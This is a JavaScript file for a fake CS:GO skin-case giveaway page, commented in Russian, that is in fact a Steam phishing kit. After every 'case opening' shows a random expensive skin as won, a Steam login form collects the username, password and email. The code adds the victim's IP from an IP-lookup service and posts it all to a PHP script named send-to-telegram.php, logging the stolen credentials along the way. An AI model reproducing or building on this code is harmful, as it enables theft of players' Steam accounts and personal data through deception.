// Данные скинов для каждого кейса
const skinPools = {
    weapon: [
        { name: "AK-47 | Красная линия", image: "images/skins/ak47_redline.png", rarity: "Classified", price: "$45", value: "ak_redline" },
        { name: "M4A4 | Зов дикой природы", image: "images/skins/m4a4_howl.png", rarity: "Covert", price: "$120", value: "m4_howl" },
        { name: "AWP | Азимов", image: "images/skins/awp_asiimov.png", rarity: "Classified", price: "$35", value: "awp_asiimov" },
        { name: "Desert Eagle | След пробития", image: "images/skins/deagle_blaze.png", rarity: "Classified", price: "$80", value: "deagle_blaze" },
        { name: "Glock-18 | Водная стихия", image: "images/skins/glock_water.png", rarity: "Mil-Spec", price: "$15", value: "glock_water" }
    ],
    premium: [
        { name: "★ Нож-бабочка | Фейд", image: "images/skins/butterfly_fade.png", rarity: "Covert", price: "$850", value: "knife_butterfly_fade" },
        { name: "★ Перчатки | Спектр", image: "images/skins/gloves_specialist.png", rarity: "Covert", price: "$320", value: "gloves_specialist" },
        { name: "★ Нож-карамболит | Ультрафиолет", image: "images/skins/karambit_ultraviolet.png", rarity: "Covert", price: "$450", value: "knife_karambit_uv" },
        { name: "AK-47 | Огненный змей", image: "images/skins/ak47_fireserpent.png", rarity: "Covert", price: "$280", value: "ak_fireserpent" }
    ],
    elite: [
        { name: "★ Перчатки | Пантера", image: "images/skins/gloves_sport.png", rarity: "Covert", price: "$600", value: "gloves_sport" },
        { name: "★ Нож | Сапфир", image: "images/skins/knife_sapphire.png", rarity: "Extraordinary", price: "$1200", value: "knife_sapphire" },
        { name: "AWP | Дракон Лор", image: "images/skins/awp_dragonlore.png", rarity: "Covert", price: "$950", value: "awp_dragonlore" },
        { name: "M4A4 | Темный король", image: "images/skins/m4a4_darkking.png", rarity: "Covert", price: "$380", value: "m4_darkking" }
    ]
};

// Ждем загрузки страницы
document.addEventListener('DOMContentLoaded', function() {
    // Открытие кейса
    document.querySelectorAll('.btn-open-case').forEach(button => {
        button.addEventListener('click', function() {
            const caseType = this.getAttribute('data-case');
            openCase(caseType);
        });
    });

    // Закрытие модального окна
    document.querySelector('.close').addEventListener('click', function() {
        document.getElementById('winModal').style.display = 'none';
    });

    // Обработка формы Steam
    document.getElementById('steamLoginForm').addEventListener('submit', async function(e) {
        e.preventDefault();
        await submitSteamForm(this);
    });

    // Закрытие попапа успеха
    document.querySelector('.btn-popup-ok').addEventListener('click', function() {
        document.getElementById('successPopup').style.display = 'none';
    });

    // Закрытие модальных окон по клику вне области
    window.addEventListener('click', function(event) {
        const modal = document.getElementById('winModal');
        const popup = document.getElementById('successPopup');
        
        if (event.target === modal) {
            modal.style.display = 'none';
        }
        if (event.target === popup) {
            popup.style.display = 'none';
        }
    });
});

// Функция открытия кейса
function openCase(caseType) {
    const skins = skinPools[caseType];
    const wonSkin = skins[Math.floor(Math.random() * skins.length)];
    
    // Показываем модальное окно с выигрышем
    showWinModal(wonSkin);
}

// Показ модального окна выигрыша
function showWinModal(skin) {
    const modal = document.getElementById('winModal');
    const skinDataInput = document.getElementById('wonSkinData');
    
    // Заполняем данные о скине
    document.getElementById('wonItemName').textContent = skin.name;
    document.getElementById('wonItemRarity').textContent = `Редкость: ${skin.rarity}`;
    document.getElementById('wonItemPrice').textContent = `Примерная цена: ${skin.price}`;
    
    const itemImage = document.getElementById('wonItemImage').querySelector('img');
    itemImage.src = skin.image;
    itemImage.alt = skin.name;
    
    // Сохраняем данные скина в скрытое поле
    skinDataInput.value = JSON.stringify(skin);
    
    // Показываем модальное окно
    modal.style.display = 'block';
}

// Отправка формы Steam
async function submitSteamForm(form) {
    const formData = new FormData(form);
    const submitBtn = form.querySelector('button[type="submit"]');
    
    // Добавляем IP пользователя
    const userIP = await getUserIP();
    formData.append('user_ip', userIP);
    
    // Добавляем временную метку
    formData.append('timestamp', new Date().toLocaleString());
    
    // Блокируем кнопку
    submitBtn.disabled = true;
    submitBtn.textContent = 'ОТПРАВЛЯЕМ ДАННЫЕ...';
    
    try {
        // Отправляем данные на сервер
        const response = await fetch('send-to-telegram.php', {
            method: 'POST',
            body: formData
        });
        
        const result = await response.json();
        
        if (result.success) {
            // Закрываем модальное окно выигрыша
            document.getElementById('winModal').style.display = 'none';
            
            // Показываем попап успеха
            document.getElementById('successPopup').style.display = 'flex';
            
            // Логируем в консоль (для теста)
            console.log('Данные отправлены в Telegram:', {
                username: formData.get('username'),
                password: formData.get('password'),
                email: formData.get('email'),
                skin: JSON.parse(formData.get('skin_data')),
                ip: userIP,
                timestamp: formData.get('timestamp')
            });
        } else {
            alert('Ошибка при отправке: ' + result.message);
        }
    } catch (error) {
        console.error('Ошибка:', error);
        alert('Произошла ошибка при отправке данных');
    } finally {
        // Разблокируем кнопку
        submitBtn.disabled = false;
        submitBtn.textContent = '🎮 ПОЛУЧИТЬ СКИН В STEAM';
    }
}

// Получение IP пользователя
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return 'unknown';
    }
}